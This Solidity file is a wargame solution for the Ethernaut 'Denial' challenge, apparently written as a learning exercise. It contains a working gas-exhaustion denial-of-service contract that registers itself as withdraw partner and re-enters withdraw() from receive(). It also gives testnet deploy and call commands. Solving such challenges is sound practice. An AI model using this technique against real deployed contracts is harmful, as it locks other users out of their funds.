// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/* Marcos Broc
* Zaragoza, Spain - 10/12/2026
* Refreshing my knowledge of Solidity and smart contracts
* by solving all of the Ethernaut challenges.
*/

/*
* Deploying this contract and setting it as the withdraw partner of the Denial instance will make
* the Denial contract run out of gas when trying to withdraw funds.
* Challenge constraints: gas limit should be 1,000,000 (our receive() function will use more than).
* Calling withdraw() will fail as required, and we can test it ourselves upon deploying.
*
* > forge create DenialHack --rpc-url ${SEPOLIA_RPC_URL} --account updraft --broadcast --constructor-args ${DENIAL_INSTANCE_ADDRESS}
* > cast send ${DENIAL_INSTANCE_ADDRESS} --rpc-url ${SEPOLIA_RPC_URL} --account updraft "withdraw()" --gas-limit 10000000
*/
interface IDenial {
    function withdraw() external;
    function setWithdrawPartner(address) external;
}

contract DenialHack {
    IDenial denialInstance;

    constructor(address denialInstanceAddress) {
        denialInstance = IDenial(denialInstanceAddress);
        denialInstance.setWithdrawPartner(address(this));
    }

    /**
     * Option 1: infinite loop to run out of gas
     * while (true) {}
     * Option 2: recursive call to eventually run out of gas
     * denialInstance.withdraw();
     */
    receive() external payable {
        denialInstance.withdraw();
    }
}

